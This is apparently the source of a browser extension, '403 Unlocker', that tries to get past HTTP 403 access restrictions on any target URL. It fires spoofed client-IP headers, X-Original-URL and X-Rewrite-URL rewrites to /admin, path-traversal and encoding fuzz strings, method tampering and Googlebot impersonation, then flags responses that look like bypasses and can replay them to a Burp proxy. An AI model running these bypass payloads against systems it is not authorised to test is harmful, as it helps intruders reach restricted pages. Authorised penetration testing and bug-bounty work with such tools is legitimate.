class FourOhThreeUnlocker {
    constructor() {
        this.targetUrl = '';
        this.selectedTechniques = new Set();
        this.results = [];
        this.isRunning = false;
        this.payloads = {};
        this.responseHeaders = {};
        this.testCount = 0;
        this.successCount = 0;
        this.originalStatus = null;
        this.backgroundAvailable = false;

        // Burp Suite forwarding settings (persisted via chrome.storage.local)
        this.burpSettings = {
            enabled: false,
            host: '127.0.0.1',
            port: '8080',
            codes: [200]
        };
        this.burpForwardCount = 0;

        this.initializeEventListeners();
        this.checkBackgroundConnection();
        this.loadPayloads();
        this.loadBurpSettings();
    }

    // ---------- Burp Suite settings ----------

    async loadBurpSettings() {
        try {
            const stored = await chrome.storage.local.get('burpSettings');
            if (stored && stored.burpSettings) {
                this.burpSettings = { ...this.burpSettings, ...stored.burpSettings };
            }
        } catch (error) {
            console.log('Could not load Burp settings, using defaults:', error.message);
        }
        this.applyBurpSettingsToUI();
    }

    applyBurpSettingsToUI() {
        const hostInput = document.getElementById('burpHost');
        const portInput = document.getElementById('burpPort');
        const enabledInput = document.getElementById('burpEnabled');
        if (hostInput) hostInput.value = this.burpSettings.host;
        if (portInput) portInput.value = this.burpSettings.port;
        if (enabledInput) enabledInput.checked = !!this.burpSettings.enabled;

        document.querySelectorAll('#codeGrid input[type="checkbox"]').forEach(chip => {
            const code = chip.dataset.code;
            if (code === 'custom') return;
            chip.checked = this.burpSettings.codes.includes(parseInt(code, 10));
            chip.closest('.code-chip').classList.toggle('active', chip.checked);
        });

        const standardCodes = [200, 201, 204, 301, 302, 307, 308];
        const extraCodes = this.burpSettings.codes.filter(c => !standardCodes.includes(c));
        const customToggle = document.getElementById('customCodeToggle');
        const customInput = document.getElementById('customCodes');
        if (extraCodes.length > 0 && customToggle && customInput) {
            customToggle.checked = true;
            customInput.style.display = 'block';
            customInput.value = extraCodes.join(',');
        }

        this.updateBurpBadge();
    }

    updateBurpBadge() {
        const badge = document.getElementById('burpBadge');
        if (!badge) return;
        if (this.burpSettings.enabled) {
            badge.textContent = `BURP ON (${this.burpSettings.host}:${this.burpSettings.port})`;
            badge.classList.remove('off');
            badge.classList.add('on');
        } else {
            badge.textContent = 'BURP OFF';
            badge.classList.remove('on');
            badge.classList.add('off');
        }
    }

    toggleSettingsPanel() {
        const panel = document.getElementById('settingsPanel');
        if (!panel) return;
        panel.style.display = panel.style.display === 'none' ? 'block' : 'none';
    }

    async saveBurpSettings() {
        const host = (document.getElementById('burpHost').value || '127.0.0.1').trim();
        const port = (document.getElementById('burpPort').value || '8080').trim();
        const enabled = document.getElementById('burpEnabled').checked;

        const codes = [];
        document.querySelectorAll('#codeGrid input[type="checkbox"]').forEach(chip => {
            if (chip.dataset.code !== 'custom' && chip.checked) {
                codes.push(parseInt(chip.dataset.code, 10));
            }
        });

        const customInput = document.getElementById('customCodes');
        const customToggle = document.getElementById('customCodeToggle');
        if (customToggle && customToggle.checked && customInput && customInput.value.trim()) {
            customInput.value.split(',').forEach(part => {
                const n = parseInt(part.trim(), 10);
                if (!isNaN(n) && !codes.includes(n)) codes.push(n);
            });
        }

        if (codes.length === 0) codes.push(200);

        // Basic validation so we don't silently store garbage
        const portNum = parseInt(port, 10);
        if (isNaN(portNum) || portNum < 1 || portNum > 65535) {
            this.addResult('error', 'Burp port must be a number between 1 and 65535');
            return;
        }
        const ipPattern = /^(localhost|(\d{1,3}\.){3}\d{1,3})$/;
        if (!ipPattern.test(host)) {
            this.addResult('error', 'Burp IP looks invalid — use an IPv4 address or "localhost"');
            return;
        }

        this.burpSettings = { enabled, host, port, codes };

        try {
            await chrome.storage.local.set({ burpSettings: this.burpSettings });
            this.addResult('info', `Burp settings saved: ${host}:${port} | forwarding on [${codes.join(', ')}] | ${enabled ? 'enabled' : 'disabled'}`);
        } catch (error) {
            this.addResult('error', `Could not persist Burp settings: ${error.message}`);
        }

        this.updateBurpBadge();
    }

    // Replays a matched request through the configured Burp listener so it
    // shows up in Burp's HTTP history. Routing is done in the background
    // service worker via chrome.proxy, scoped to just this one replay.
    async sendToBurp(url, method, headers, status) {
        if (!this.burpSettings.enabled) return;
        if (!this.burpSettings.codes.includes(status)) return;

        if (!this.backgroundAvailable) {
            this.addResult('error', 'Cannot reach Burp: background script unavailable');
            return;
        }

        try {
            const result = await chrome.runtime.sendMessage({
                action: 'sendToBurp',
                url,
                method,
                headers,
                burpHost: this.burpSettings.host,
                burpPort: this.burpSettings.port
            });

            if (result && result.ok) {
                this.burpForwardCount++;
                this.addResult('info', `→ Sent to Burp (${this.burpSettings.host}:${this.burpSettings.port}): ${method} ${url}`);
            } else {
                this.addResult('error', `Burp forward failed: ${result && result.error ? result.error : 'unknown error'}`);
            }
        } catch (error) {
            this.addResult('error', `Burp forward failed: ${error.message}`);
        }
    }
    
    async checkBackgroundConnection() {
        try {
            const response = await chrome.runtime.sendMessage({action: 'ping'});
            if (response && response.status === 'alive') {
                this.backgroundAvailable = true;
                this.addResult('info', 'Background script connected successfully');
            }
        } catch (error) {
            this.backgroundAvailable = false;
            this.addResult('info', 'Using direct fetch mode (background script unavailable)');
        }
    }
    
    initializeEventListeners() {
        document.getElementById('startBtn').addEventListener('click', () => this.startBypass());
        document.getElementById('exportBtn').addEventListener('click', () => this.exportResults());
        document.getElementById('currentUrlBtn').addEventListener('click', () => this.getCurrentTabUrl());
        
        document.querySelectorAll('.option-btn').forEach(btn => {
            btn.addEventListener('click', (e) => this.toggleTechnique(e.target));
        });
        
        document.getElementById('targetUrl').addEventListener('input', (e) => {
            this.targetUrl = e.target.value;
        });

        // Burp Suite settings panel
        document.getElementById('settingsBtn').addEventListener('click', () => this.toggleSettingsPanel());
        document.getElementById('saveSettingsBtn').addEventListener('click', () => this.saveBurpSettings());

        document.querySelectorAll('#codeGrid .code-chip input[type="checkbox"]').forEach(chip => {
            chip.addEventListener('change', (e) => {
                if (e.target.dataset.code === 'custom') {
                    document.getElementById('customCodes').style.display = e.target.checked ? 'block' : 'none';
                } else {
                    e.target.closest('.code-chip').classList.toggle('active', e.target.checked);
                }
            });
        });
    }
    
    async getCurrentTabUrl() {
        try {
            const [tab] = await chrome.tabs.query({ active: true, currentWindow: true });
            if (tab && tab.url) {
                document.getElementById('targetUrl').value = tab.url;
                this.targetUrl = tab.url;
                this.addResult('info', `Current tab URL loaded: ${tab.url}`);
            }
        } catch (error) {
            this.addResult('error', `Error getting current tab URL: ${error.message}`);
        }
    }
    
    async loadPayloads() {
        try {
            const payloadFiles = [
                'Headers_with_values.txt',
                'raw_headers.txt',
                'user-agents_enum.txt',
                'url_fuzzing.txt'
            ];
            
            for (const file of payloadFiles) {
                try {
                    const response = await fetch(chrome.runtime.getURL(`payloads/${file}`));
                    const text = await response.text();
                    this.payloads[file] = text.split('\n').filter(line => line.trim() !== '');
                } catch (error) {
                    console.error(`Error loading ${file}:`, error);
                    this.loadFallbackPayloads();
                }
            }
            
            this.addResult('info', 'Payloads loaded successfully');
        } catch (error) {
            console.error('Error loading payloads:', error);
            this.loadFallbackPayloads();
        }
    }
    
    loadFallbackPayloads() {
        this.payloads = {
            'Headers_with_values.txt': [
                'X-Originally-Forwarded-For: 127.0.0.1',
                'X-Forwarded-For: 127.0.0.1',
                'X-Remote-IP: 127.0.0.1',
                'X-Client-IP: 127.0.0.1',
                'X-Real-IP: 127.0.0.1',
                'X-Original-URL: /admin',
                'X-Rewrite-URL: /admin',
                'X-Host: 127.0.0.1',
                'Referer: /admin/console',
                'CF-Connecting-IP: 127.0.0.1',
                'True-Client-IP: 127.0.0.1',
                'X-Forwarded-Host: 127.0.0.1',
                'X-HTTP-Method-Override: GET',
                'X-Original-Remote-Addr: 127.0.0.1',
                'X-Forwarded-Server: 127.0.0.1',
                'X-Forwarded-Proto: https',
                'X-Cluster-Client-IP: 127.0.0.1',
                'X-Forwarded: 127.0.0.1',
                'Forwarded-For: 127.0.0.1',
                'Forwarded: for=127.0.0.1',
                'X-Originating-IP: 127.0.0.1',
                'X-Remote-Addr: 127.0.0.1',
                'X-ProxyUser-Ip: 127.0.0.1'
            ],
            'raw_headers.txt': [
                'X-Originally-Forwarded-For',
                'X-Forwarded-For',
                'X-Remote-IP',
                'X-Client-IP',
                'X-Real-IP',
                'X-Original-URL',
                'X-Rewrite-URL',
                'X-Host',
                'Referer',
                'CF-Connecting-IP',
                'True-Client-IP',
                'X-Forwarded-Host',
                'X-HTTP-Method-Override',
                'X-Original-Remote-Addr',
                'X-Forwarded-Server',
                'X-Cluster-Client-IP',
                'X-Originating-IP',
                'X-Remote-Addr',
                'X-ProxyUser-Ip'
            ],
            'user-agents_enum.txt': [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
                'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
                'Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1',
                'Mozilla/5.0 (iPad; CPU OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1',
                'Mozilla/5.0 (Android 11; Mobile; rv:89.0) Gecko/89.0 Firefox/89.0',
                'Googlebot/2.1 (+http://www.google.com/bot.html)',
                'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)',
                'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
                'Mozilla/5.0 (Linux; Android 6.0.1; Nexus 5X Build/MMB29P) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.90 Mobile Safari/537.36 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
                'curl/7.68.0',
                'wget/1.20.3',
                'python-requests/2.25.1',
                'PostmanRuntime/7.28.0'
            ],
            'url_fuzzing.txt': [
                'admin/..%00', 'admin/..%01', 'admin/..%0a', 'admin/..%0d', 'admin/..%09',
                'admin/...', 'admin/~root', 'admin/~admin', 'admin/%20/', 'admin/%2e%2e/',
                'admin/%252e%252e/', 'admin/%c0%af/', 'admin/%e0%80%af', 'admin/?', 'admin?',
                'admin??', 'admin/?/', 'admin/??', 'admin/??/', 'admin/..', 'admin/../',
                'admin/./', 'admin/.', 'admin/.//', 'admin/*', 'admin//*', 'admin/%2f',
                'admin/%2f/', 'admin/%20', 'admin/%20/', 'admin/%09', 'admin/%09/',
                'admin/%0a', 'admin/%0a/', 'admin/%0d', 'admin/%0d/', 'admin/%25',
                'admin/%25/', 'admin/%23', 'admin/%23/', 'admin/%26', 'admin/%3f',
                'admin/%3f/', 'admin/%26/', 'admin/#', 'admin/#/', 'admin/#/./',
                './admin', './admin/', '..;/admin', '..;/admin/', '.;/admin', '.;/admin/',
                ';/admin', ';/admin/', '/;//admin', '/;//admin/', 'admin/./', '%2e/admin',
                '%2e/admin/', '%20/admin/%20', '%20/admin/%20/', 'admin/..;/',
                'admin.json', 'admin/.json', 'admin..;/', 'admin;/', 'admin%00',
                'admin.css', 'admin.html', 'admin?id=1', 'admin~', 'admin#',
                'admin/~', 'admin/°/', 'admin/&', 'admin/-', 'admin\/\/',
                'admin/..%3B/', 'admin/;%2f..%2f..%2f', 'admin', 'admin/',
                'admin/..\;/', '*/admin', '*/admin/', '/admin//', '//admin///',
                './admin/./', 'admin%00', 'admin/%00'
            ]
        };
    }
    
    toggleTechnique(btn) {
        const technique = btn.dataset.technique;
        
        if (technique === 'all') {
            const allTechniques = ['headers', 'methods', 'paths', 'encoding', 'useragent'];
            if (this.selectedTechniques.has('all')) {
                this.selectedTechniques.clear();
                document.querySelectorAll('.option-btn').forEach(b => b.classList.remove('active'));
            } else {
                this.selectedTechniques.clear();
                allTechniques.forEach(t => this.selectedTechniques.add(t));
                this.selectedTechniques.add('all');
                document.querySelectorAll('.option-btn').forEach(b => b.classList.add('active'));
            }
        } else {
            if (this.selectedTechniques.has(technique)) {
                this.selectedTechniques.delete(technique);
                btn.classList.remove('active');
            } else {
                this.selectedTechniques.add(technique);
                btn.classList.add('active');
            }
            
            if (this.selectedTechniques.has('all')) {
                this.selectedTechniques.delete('all');
                document.querySelector('[data-technique="all"]').classList.remove('active');
            }
        }
    }
    
    async startBypass() {
        if (!this.targetUrl) {
            this.addResult('error', 'Please enter a target URL');
            return;
        }
        
        if (this.selectedTechniques.size === 0) {
            this.addResult('error', 'Please select at least one technique');
            return;
        }
        
        this.isRunning = true;
        this.results = [];
        this.testCount = 0;
        this.successCount = 0;
        this.responseHeaders = {};
        this.originalStatus = null;
        
        document.getElementById('startBtn').disabled = true;
        document.getElementById('results').style.display = 'block';
        document.getElementById('statusBar').style.display = 'block';
        document.getElementById('results').innerHTML = '';
        
        // Clean target URL
        this.targetUrl = this.targetUrl.trim();
        if (this.targetUrl.endsWith('/')) {
            this.targetUrl = this.targetUrl.slice(0, -1);
        }
        
        this.updateStatus('Initializing bypass techniques...');
        
        try {
            // Test original URL first to get baseline
            await this.testOriginalUrl();
            
            if (this.selectedTechniques.has('headers') || this.selectedTechniques.has('all')) {
                await this.testHeaders();
            }
            
            if (this.selectedTechniques.has('methods') || this.selectedTechniques.has('all')) {
                await this.testMethods();
            }
            
            if (this.selectedTechniques.has('paths') || this.selectedTechniques.has('all')) {
                await this.testPaths();
            }
            
            if (this.selectedTechniques.has('encoding') || this.selectedTechniques.has('all')) {
                await this.testEncoding();
            }
            
            if (this.selectedTechniques.has('useragent') || this.selectedTechniques.has('all')) {
                await this.testUserAgents();
            }
            
            // Test protocol variations
            await this.testProtocolVariations();
            
            // Test compound techniques
            await this.testCompoundTechniques();
            
            this.updateStatus('Bypass scan completed');
            this.updateProgress(100);
            
            this.addResult('info', `Scan completed! Tested ${this.testCount} requests, found ${this.successCount} successful bypass(es)`);
            
            // Show collected headers
            if (Object.keys(this.responseHeaders).length > 0) {
                this.addResult('info', 'Collected response headers for analysis:');
                Object.entries(this.responseHeaders).forEach(([key, value]) => {
                    this.addResult('info', `${key}: ${value}`);
                });
            }
            
        } catch (error) {
            this.addResult('error', `Error during bypass: ${error.message}`);
        } finally {
            this.isRunning = false;
            document.getElementById('startBtn').disabled = false;
            document.getElementById('exportBtn').style.display = 'block';
        }
    }
    
    async testOriginalUrl() {
        this.updateStatus('Testing original URL...');
        const result = await this.testRequest(this.targetUrl, {}, 'GET', 'Original URL');
        this.originalStatus = result.status;
        this.addResult('info', `Baseline status: ${result.status} (${result.statusText || 'Unknown'})`);
    }
    
    async testHeaders() {
        this.updateStatus('Testing bypass headers...');
        let progress = 0;
        
        const headersWithValues = this.payloads['Headers_with_values.txt'] || [];
        const rawHeaders = this.payloads['raw_headers.txt'] || [];
        const total = headersWithValues.length + rawHeaders.length;
        
        // Test headers with predefined values
        for (const header of headersWithValues) {
            if (header.includes(': ')) {
                const [key, value] = header.split(': ', 2);
                await this.testRequest(this.targetUrl, { [key]: value }, 'GET', `Header: ${header}`);
            }
            progress++;
            this.updateProgress((progress / total) * 20);
            await this.delay(50);
        }
        
        // Test raw headers with localhost IP and domain IP
        const testIPs = ['127.0.0.1', '10.0.0.1', '192.168.1.1', '172.16.0.1'];
        
        for (const headerKey of rawHeaders) {
            for (const ip of testIPs) {
                await this.testRequest(this.targetUrl, { [headerKey]: ip }, 'GET', `Header: ${headerKey}: ${ip}`);
                progress++;
                this.updateProgress((progress / (total * testIPs.length)) * 20);
                await this.delay(50);
            }
        }
    }
    
    async testMethods() {
        this.updateStatus('Testing HTTP methods...');
        let progress = 0;
        
        const methods = ['GET', 'HEAD', 'POST', 'PUT', 'DELETE', 'CONNECT', 'OPTIONS', 'TRACE', 'PATCH', 'INVENTED', 'HACK'];
        
        for (const method of methods) {
            // Test direct method
            await this.testRequest(this.targetUrl, {}, method, `Method: ${method}`);
            
            // Test with X-HTTP-Method-Override header
            await this.testRequest(this.targetUrl, { 'X-HTTP-Method-Override': method }, 'GET', `Method Override: ${method}`);
            
            progress++;
            this.updateProgress(20 + (progress / methods.length) * 20);
            await this.delay(50);
        }
    }
    
    async testPaths() {
        this.updateStatus('Testing path bypasses...');
        let progress = 0;
        
        const pathPayloads = this.payloads['url_fuzzing.txt'] || [];
        const urlParts = this.targetUrl.split('/');
        const baseUrl = urlParts.slice(0, 3).join('/');
        const pathPart = urlParts.slice(3).join('/');
        
        for (const payload of pathPayloads) {
            let testUrl;
            
            if (this.targetUrl.split('/').length === 3) {
                // Root domain case
                testUrl = this.targetUrl + '/' + payload.replace('admin', pathPart || 'admin');
            } else {
                // Subdirectory case
                const modifiedPayload = payload.replace('admin', pathPart || 'admin');
                testUrl = baseUrl + '/' + modifiedPayload;
            }
            
            await this.testRequest(testUrl, {}, 'GET', `Path: ${payload}`);
            
            // Test uppercase version
            const uppercaseUrl = testUrl.replace(/\/[^\/]+$/, match => match.toUpperCase());
            if (uppercaseUrl !== testUrl) {
                await this.testRequest(uppercaseUrl, {}, 'GET', `Path (uppercase): ${payload}`);
            }
            
            progress++;
            this.updateProgress(40 + (progress / pathPayloads.length) * 20);
            await this.delay(30);
        }
    }
    
    async testEncoding() {
        this.updateStatus('Testing encoding bypasses...');
        
        const encodingPayloads = [
            this.targetUrl + '%00',
            this.targetUrl + '%20',
            this.targetUrl + '?',
            this.targetUrl + '#',
            this.targetUrl + '/',
            this.targetUrl + '//',
            this.targetUrl + '/./',
            this.targetUrl + '/../',
            this.targetUrl + '/~',
            this.targetUrl + '/*',
            this.targetUrl.replace(/\/([^\/]*)$/, '/%2E%2E%2F$1'),
            this.targetUrl.replace(/\/([^\/]*)$/, '/%252E%252E%252F$1'),
            this.targetUrl.replace(/\/([^\/]*)$/, '/..%3B/$1'),
            this.targetUrl.replace(/\/([^\/]*)$/, '/.%2e/$1')
        ];
        
        // URL encode parts of the path
        const urlParts = this.targetUrl.split('/');
        if (urlParts.length > 3) {
            const lastPart = urlParts[urlParts.length - 1];
            if (lastPart.length > 0) {
                const encodedChar = this.urlEncode(lastPart.charAt(0));
                const doubleEncodedChar = this.doubleUrlEncode(lastPart.charAt(0));
                
                encodingPayloads.push(this.targetUrl.replace(lastPart, encodedChar + lastPart.slice(1)));
                encodingPayloads.push(this.targetUrl.replace(lastPart, doubleEncodedChar + lastPart.slice(1)));
            }
        }
        
        let progress = 0;
        for (const url of encodingPayloads) {
            await this.testRequest(url, {}, 'GET', `Encoded URL: ${url}`);
            progress++;
            this.updateProgress(60 + (progress / encodingPayloads.length) * 15);
            await this.delay(50);
        }
    }
    
    async testUserAgents() {
        this.updateStatus('Testing User-Agent bypasses...');
        let progress = 0;
        
        const userAgents = this.payloads['user-agents_enum.txt'] || [];
        
        for (const userAgent of userAgents) {
            await this.testRequest(this.targetUrl, { 'User-Agent': userAgent }, 'GET', `User-Agent: ${userAgent.substring(0, 50)}...`);
            progress++;
            this.updateProgress(75 + (progress / userAgents.length) * 10);
            await this.delay(100);
        }
    }
    
    async testProtocolVariations() {
        this.updateStatus('Testing protocol variations...');
        
        const variations = [];
        if (this.targetUrl.startsWith('https://')) {
            variations.push(this.targetUrl.replace('https://', 'http://'));
        } else if (this.targetUrl.startsWith('http://')) {
            variations.push(this.targetUrl.replace('http://', 'https://'));
        }
        
        for (const url of variations) {
            await this.testRequest(url, {}, 'GET', `Protocol variation: ${url}`);
            await this.delay(100);
        }
    }
    
    async testCompoundTechniques() {
        this.updateStatus('Testing compound techniques...');
        
        const compoundTests = [
            // Method + Header combinations
            { method: 'POST', headers: { 'X-HTTP-Method-Override': 'GET', 'X-Forwarded-For': '127.0.0.1' } },
            { method: 'PUT', headers: { 'X-Real-IP': '127.0.0.1', 'X-Original-URL': '/admin' } },
            { method: 'HEAD', headers: { 'X-Rewrite-URL': '/admin', 'Referer': this.targetUrl } },
            
            // Multiple headers
            { method: 'GET', headers: { 
                'X-Forwarded-For': '127.0.0.1',
                'X-Real-IP': '127.0.0.1',
                'X-Original-URL': '/admin',
                'Referer': this.targetUrl + '/admin'
            }},
            
            // User-Agent + IP headers
            { method: 'GET', headers: {
                'User-Agent': 'Googlebot/2.1 (+http://www.google.com/bot.html)',
                'X-Forwarded-For': '66.249.66.1'
            }}
        ];
        
        let progress = 0;
        for (const test of compoundTests) {
            await this.testRequest(this.targetUrl, test.headers, test.method, `Compound: ${test.method} + ${Object.keys(test.headers).join(', ')}`);
            progress++;
            this.updateProgress(85 + (progress / compoundTests.length) * 15);
            await this.delay(100);
        }
    }
    
    // UPDATED METHOD - This replaces the original testRequest method
    async testRequest(url, headers, method, description) {
        try {
            this.testCount++;
            const startTime = Date.now();
            let response;
            
            if (this.backgroundAvailable) {
                // Try background script first
                try {
                    response = await chrome.runtime.sendMessage({
                        action: 'makeRequest',
                        url: url,
                        method: method,
                        headers: headers
                    });
                } catch (bgError) {
                    console.log('Background script failed, falling back to direct fetch:', bgError);
                    this.backgroundAvailable = false;
                    response = await this.directFetch(url, method, headers);
                }
            } else {
                // Direct fetch
                response = await this.directFetch(url, method, headers);
            }
            
            const duration = Date.now() - startTime;
            
            // Get content length from response headers
            const contentLength = response.headers && response.headers['content-length'] 
                ? `${response.headers['content-length']} bytes`
                : 'Unknown';
            
            // Check if this is a successful bypass
            const isSuccessful = this.isSuccessfulBypass(response.status, response.statusText);
            
            // Determine result type based on status code
            let resultType = 'info';
            if (isSuccessful) {
                resultType = 'success';
            } else if (response.status === 404) {
                resultType = 'error'; // This will make 404s appear in red
            }

            // If Burp forwarding is enabled and this response matches one of the
            // user-selected status codes, replay the exact request through Burp.
            if (response.status) {
                this.sendToBurp(url, method, headers, response.status);
            }
            
            if (isSuccessful) {
                this.addResult('success', `✓ POTENTIAL BYPASS: ${description} | Status: ${response.status} ${response.statusText} | Size: ${contentLength}`);
                this.successCount++;
                this.results.push({
                    type: 'success',
                    url: url,
                    headers: headers,
                    method: method,
                    description: description,
                    status: response.status,
                    statusText: response.statusText,
                    contentLength: contentLength,
                    duration: duration
                });
            } else {
                // Use the determined result type (error for 404, info for others)
                this.addResult(resultType, `[TEST] ${description} | Status: ${response.status} ${response.statusText} | Size: ${contentLength}`);
            }
            
            // Store headers for analysis
            if (response.headers) {
                Object.entries(response.headers).forEach(([key, value]) => {
                    this.responseHeaders[key] = value;
                });
            }
            
            return response;
            
        } catch (error) {
            this.addResult('error', `✗ ERROR: ${description} | ${error.message}`);
            return { status: 0, statusText: 'Error', error: error.message };
        }
    }
    
    // UPDATED METHOD - This replaces the original directFetch method
    async directFetch(url, method = 'GET', headers = {}) {
        try {
            const fetchOptions = {
                method: method,
                headers: {
                    'Accept': '*/*',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                    ...headers
                },
                redirect: 'manual',
                mode: 'cors'
            };

            // Add body for POST/PUT requests
            if (['POST', 'PUT', 'PATCH'].includes(method.toUpperCase()) && !headers['Content-Type']) {
                fetchOptions.headers['Content-Type'] = 'application/x-www-form-urlencoded';
                fetchOptions.body = '';
            }

            const response = await fetch(url, fetchOptions);
            
            // Extract response headers
            const responseHeaders = {};
            for (const [key, value] of response.headers.entries()) {
                responseHeaders[key] = value;
            }

            // Try to get content length from headers or estimate from response
            let contentLength = responseHeaders['content-length'];
            if (!contentLength) {
                try {
                    const responseText = await response.clone().text();
                    contentLength = responseText.length.toString();
                } catch (e) {
                    contentLength = 'Unknown';
                }
            }

            return {
                status: response.status,
                statusText: response.statusText,
                headers: responseHeaders,
                url: response.url,
                redirected: response.redirected,
                type: response.type,
                ok: response.ok
            };

        } catch (error) {
            let errorMessage = error.message;
            let status = 0;
            
            if (error.name === 'TypeError' && error.message.includes('Failed to fetch')) {
                errorMessage = 'Network error or CORS blocked';
                status = 0;
            }

            return {
                status: status,
                statusText: errorMessage,
                error: errorMessage,
                headers: {},
                url: url,
                redirected: false,
                type: 'error',
                ok: false
            };
        }
    }

    // NEW METHOD - Add this helper method
    isSuccessfulBypass(status, statusText) {
        // Consider these status codes as potential successful bypasses
        const successfulStatuses = [200, 201, 202, 204, 301, 302, 307, 308];
        
        // If original status was 403 and we get something different (and not 404), it might be a bypass
        if (this.originalStatus === 403 && status !== 403 && status !== 404) {
            return successfulStatuses.includes(status);
        }
        
        // If original status wasn't 403, look for typical success codes
        return successfulStatuses.includes(status);
    }
    
    // Helper methods (keep these as they are)
    urlEncode(char) {
        return '%' + char.charCodeAt(0).toString(16).padStart(2, '0');
    }
    
    doubleUrlEncode(char) {
        const encoded = this.urlEncode(char);
        return encoded.replace('%', '%25');
    }
    
    delay(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }
    
    updateStatus(status) {
        const statusElement = document.getElementById('statusText');
        if (statusElement) {
            statusElement.textContent = status;
        }
    }
    
    updateProgress(percentage) {
        const progressElement = document.getElementById('progressFill');
        if (progressElement) {
            progressElement.style.width = `${percentage}%`;
        }
    }
    
    addResult(type, message) {
        const resultsContainer = document.getElementById('results');
        if (!resultsContainer) return;
        
        const resultItem = document.createElement('div');
        resultItem.className = `result-item result-${type}`;
        resultItem.textContent = message;
        
        resultsContainer.appendChild(resultItem);
        resultsContainer.scrollTop = resultsContainer.scrollHeight;
    }
    
exportResults() {
    const exportData = {
        targetUrl: this.targetUrl,
        timestamp: new Date().toISOString(),
        summary: {
            totalTests: this.testCount,
            successfulBypasses: this.successCount,
        },
        results: this.results
    };

    const blob = new Blob([JSON.stringify(exportData, null, 2)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `403-unlocker-results-${Date.now()}.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);

    this.addResult('info', 'Results exported successfully');
}

}

document.addEventListener('DOMContentLoaded', () => {
    const unlocker = new FourOhThreeUnlocker();
});

  // Footer with your social media
  const footer = document.createElement('div');
  footer.className = 'footer-links';
  footer.innerHTML = `
    <div style="color:#0f0; text-align:center; font-size:12px; margin-top:45px;">Created by <b>D4RK TIG3R</b></div>
    <div style="text-align:center; margin-top:15px;">
      <a href="https://github.com/D4RKTIG3R" target="_blank" style="color:#f44; margin:0 6px">GitHub</a>
      <a href="https://twitter.com/D4RKTIG3R" target="_blank" style="color:#f44; margin:0 6px">Twitter</a>
      <a href="https://bugcrowd.com/D4RKTIG3R" target="_blank" style="color:#f44; margin:0 6px">BugCrowd</a>
      <a href="https://hackerone.com/D4RKTIG3R" target="_blank" style="color:#f44; margin:0 6px">HackerOne</a>
    </div>
  `;
  document.body.appendChild(footer);
